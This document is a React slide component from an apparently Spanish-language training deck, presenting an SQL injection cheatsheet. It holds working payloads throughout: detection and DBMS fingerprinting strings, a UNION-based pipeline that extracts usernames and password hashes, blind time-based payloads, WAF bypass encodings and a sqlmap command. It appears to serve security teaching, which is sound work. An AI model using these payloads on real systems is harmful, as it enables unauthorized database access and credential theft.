import { SlideShell, CodeBlock } from '@/components/SlideUI';
import { ExpandableSection } from '@/components/ExpandableSection';
import { DataBadge } from '@/components/VisualElements';
import { Terminal, Search, Clock, GitBranch, BookOpen, ExternalLink, Bug, Shield } from 'lucide-react';

export function SlideCheatsheet({ number, total }: { number: number; total: number }) {
  return (
    <SlideShell
      section="Referencia"
      title="SQLi Cheatsheet"
      subtitle="Payloads, sintaxis, técnicas y recursos por DBMS"
      number={number}
      total={total}
      accent="blue"
    >
      <div className="grid lg:grid-cols-[1fr_1fr] gap-5">
        <div className="space-y-3">
          <ExpandableSection
            title="1. Detección y fingerprinting"
            icon={<Search className="w-4 h-4 text-blue-400" />}
            variant="blue"
            defaultOpen={true}
          >
            <p className="mb-2 text-xs">Primero: confirmar que el parámetro es inyectable y identificar el DBMS.</p>
            <CodeBlock code={`'  "  \`  \\
-- Romper la sintaxis del string

' OR '1'='1
" OR "1"="1
') OR ('1'='1

-- Boolean test (confirmar inyección)
' AND 1=1 --    → respuesta normal
' AND 1=2 --    → respuesta diferente

-- Fingerprinting por DBMS:
' AND @@version LIKE '%' --        → MySQL
' AND version() LIKE '%' --        → PostgreSQL
' AND @@servername LIKE '%' --     → SQL Server
' AND banner LIKE '%' --           → Oracle`} title="Detección inicial" />
            <div className="mt-2 grid grid-cols-2 gap-1.5">
              <DataBadge variant="blue">String break</DataBadge>
              <DataBadge variant="blue">Boolean test</DataBadge>
              <DataBadge variant="blue">Error fingerprint</DataBadge>
              <DataBadge variant="blue">Version banner</DataBadge>
            </div>
          </ExpandableSection>

          <ExpandableSection
            title="2. Comentarios por DBMS"
            icon={<Terminal className="w-4 h-4 text-amber-400" />}
            variant="amber"
            defaultOpen={false}
          >
            <p className="mb-2 text-xs">Los comentarios neutralizan el resto de la query original. Cada DBMS tiene sintaxis diferente.</p>
            <div className="space-y-1.5 text-xs font-mono">
              <div className="flex items-center gap-3"><span className="text-blue-400 w-20">PostgreSQL</span><code className="text-slate-400">--  /*  */</code></div>
              <div className="flex items-center gap-3"><span className="text-green-400 w-20">MySQL</span><code className="text-slate-400">--  #  /* */  /*!...*/</code></div>
              <div className="flex items-center gap-3"><span className="text-amber-400 w-20">SQL Server</span><code className="text-slate-400">--  /* */</code></div>
              <div className="flex items-center gap-3"><span className="text-cyan-400 w-20">Oracle</span><code className="text-slate-400">--  /* */</code></div>
              <div className="flex items-center gap-3"><span className="text-slate-400 w-20">SQLite</span><code className="text-slate-400">--  /* */</code></div>
            </div>
            <p className="mt-2 text-xs text-slate-500">
              <strong className="text-amber-400">MySQL inline:</strong> <code className="font-mono">/*!12345 UNION*/</code> — ejecuta solo si versión ≥ 12345. Útil para WAF bypass.
            </p>
          </ExpandableSection>

          <ExpandableSection
            title="3. UNION-Based — extracción completa"
            icon={<GitBranch className="w-4 h-4 text-red-400" />}
            variant="red"
            defaultOpen={false}
          >
            <CodeBlock code={`-- Paso 1: contar columnas
ORDER BY 1--  ORDER BY 2--  ORDER BY 3--
-- (hasta que dé error)

-- Paso 2: enumerar tablas
UNION SELECT table_name, NULL FROM
  information_schema.tables--

-- Paso 3: enumerar columnas
UNION SELECT column_name, NULL FROM
  information_schema.columns
  WHERE table_name='users'--

-- Paso 4: extraer datos
UNION SELECT username, password_hash
  FROM users--

-- Paso 5: extraer todo en una fila
UNION SELECT string_agg(username||':'||
  password_hash, ', '), NULL
  FROM users--`} title="Pipeline de exfiltración UNION" />
          </ExpandableSection>

          <ExpandableSection
            title="4. Blind — boolean y time-based"
            icon={<Clock className="w-4 h-4 text-amber-400" />}
            variant="amber"
            defaultOpen={false}
          >
            <CodeBlock code={`-- Boolean blind (PostgreSQL)
' AND (SELECT substring(password_hash,1,1)
  FROM users WHERE username='admin')='a'--

-- Time-based (PostgreSQL)
' AND (SELECT CASE WHEN
  ascii(substring((SELECT flag
   FROM secrets),1,1))>50
  THEN pg_sleep(5) ELSE pg_sleep(0) END)--

-- Time-based (MySQL)
' AND IF(ascii(substring(
  (SELECT flag FROM secrets),1,1))>50,
  SLEEP(5),0)-- -

-- Time-based (SQL Server)
'; IF (ASCII(SUBSTRING((SELECT TOP 1
  flag FROM secrets),1,1))>50)
  WAITFOR DELAY '0:0:5'--`} title="Payloads blind" />
          </ExpandableSection>
        </div>

        <div className="space-y-3">
          <ExpandableSection
            title="5. Funciones de extracción por DBMS"
            icon={<BookOpen className="w-4 h-4 text-cyan-400" />}
            variant="cyan"
            defaultOpen={true}
          >
            <div className="rounded-xl border border-slate-700/50 bg-slate-900/30 p-3 overflow-x-auto">
              <table className="w-full text-xs font-mono">
                <thead>
                  <tr className="border-b border-slate-700/40">
                    <th className="text-left py-1.5 text-slate-400">Función</th>
                    <th className="text-left py-1.5 text-blue-400">PostgreSQL</th>
                    <th className="text-left py-1.5 text-green-400">MySQL</th>
                    <th className="text-left py-1.5 text-amber-400">MSSQL</th>
                  </tr>
                </thead>
                <tbody className="text-slate-400">
                  <tr className="border-b border-slate-800/40"><td className="py-1 text-slate-500">Version</td><td>version()</td><td>@@version</td><td>@@version</td></tr>
                  <tr className="border-b border-slate-800/40"><td className="py-1 text-slate-500">Substring</td><td>substring(s,n,l)</td><td>substring(s,n,l)</td><td>substring(s,n,l)</td></tr>
                  <tr className="border-b border-slate-800/40"><td className="py-1 text-slate-500">Concat</td><td>s || s</td><td>concat(s,s)</td><td>s + s</td></tr>
                  <tr className="border-b border-slate-800/40"><td className="py-1 text-slate-500">Sleep</td><td>pg_sleep(n)</td><td>SLEEP(n)</td><td>WAITFOR DELAY</td></tr>
                  <tr className="border-b border-slate-800/40"><td className="py-1 text-slate-500">DB actual</td><td>current_database()</td><td>database()</td><td>db_name()</td></tr>
                  <tr className="border-b border-slate-800/40"><td className="py-1 text-slate-500">Usuario</td><td>current_user</td><td>current_user</td><td>system_user</td></tr>
                  <tr className="border-b border-slate-800/40"><td className="py-1 text-slate-500">Tablas</td><td colSpan={3} className="text-slate-500">information_schema.tables</td></tr>
                  <tr><td className="py-1 text-slate-500">Columnas</td><td colSpan={3} className="text-slate-500">information_schema.columns</td></tr>
                </tbody>
              </table>
            </div>
          </ExpandableSection>

          <ExpandableSection
            title="6. WAF Bypass — técnicas de evasión"
            icon={<Bug className="w-4 h-4 text-red-400" />}
            variant="red"
            defaultOpen={false}
          >
            <CodeBlock code={`-- URL encoding
' UNION SELECT NULL--
%27%20UNION%20SELECT%20NULL--

-- Double encoding
%2527 = ' (doble encode)

-- Case variation
' UnIoN SeLeCt NULL--

-- Inline comments (MySQL)
'/*!UNION*//*!SELECT*/ NULL--

-- Whitespace / newline
' UNION%0aSELECT%0aNULL--

-- Char() bypass
UNION SELECT CHAR(97,100,109,105,110)--

-- Hex bypass
0x61646d696e = 'admin'`} title="Técnicas de bypass" />
            <div className="mt-2 flex flex-wrap gap-1.5">
              <DataBadge variant="red">URL encoding</DataBadge>
              <DataBadge variant="red">Double encoding</DataBadge>
              <DataBadge variant="red">Case variation</DataBadge>
              <DataBadge variant="red">Inline comments</DataBadge>
              <DataBadge variant="red">Hex/Char</DataBadge>
              <DataBadge variant="red">Whitespace</DataBadge>
            </div>
          </ExpandableSection>

          <ExpandableSection
            title="7. Herramientas y recursos"
            icon={<Shield className="w-4 h-4 text-green-400" />}
            variant="green"
            defaultOpen={true}
          >
            <div className="space-y-2">
              <div className="rounded-lg bg-slate-800/30 p-2.5">
                <div className="flex items-center gap-2 mb-1">
                  <Terminal className="w-4 h-4 text-cyan-400" />
                  <span className="text-xs font-medium text-slate-200">sqlmap</span>
                  <DataBadge variant="cyan">CLI</DataBadge>
                </div>
                <div className="text-xs text-slate-500">Detección y explotación automatizada. Soporta 5 DBMS, todos los tipos de SQLi.</div>
                <code className="text-xs font-mono text-slate-600 block mt-1">sqlmap -u "http://target/page?id=1" --dbs</code>
              </div>
              <div className="rounded-lg bg-slate-800/30 p-2.5">
                <div className="flex items-center gap-2 mb-1">
                  <Search className="w-4 h-4 text-cyan-400" />
                  <span className="text-xs font-medium text-slate-200">Burp Suite / OWASP ZAP</span>
                </div>
                <div className="text-xs text-slate-500">Proxy interceptador + Scanner + Intruder para fuzzing de payloads.</div>
              </div>
              <div className="rounded-lg bg-slate-800/30 p-2.5">
                <div className="flex items-center gap-2 mb-1">
                  <BookOpen className="w-4 h-4 text-cyan-400" />
                  <span className="text-xs font-medium text-slate-200">PortSwigger Web Security Academy</span>
                </div>
                <div className="text-xs text-slate-500">Laboratorios gratuitos de SQLi (all types). El mejor recurso para practicar.</div>
              </div>
              <div className="rounded-lg bg-slate-800/30 p-2.5">
                <div className="flex items-center gap-2 mb-1">
                  <ExternalLink className="w-4 h-4 text-cyan-400" />
                  <span className="text-xs font-medium text-slate-200">PayloadsAllTheThings (GitHub)</span>
                </div>
                <div className="text-xs text-slate-500">Repositorio con cheatsheets de SQLi payloads por DBMS y técnica.</div>
              </div>
              <div className="rounded-lg bg-slate-800/30 p-2.5">
                <div className="flex items-center gap-2 mb-1">
                  <Bug className="w-4 h-4 text-cyan-400" />
                  <span className="text-xs font-medium text-slate-200">DVWA / OWASP Juice Shop</span>
                </div>
                <div className="text-xs text-slate-500">Aplicaciones vulnerables intencionalmente para practicar en entorno legal.</div>
              </div>
            </div>
          </ExpandableSection>
        </div>
      </div>
    </SlideShell>
  );
}
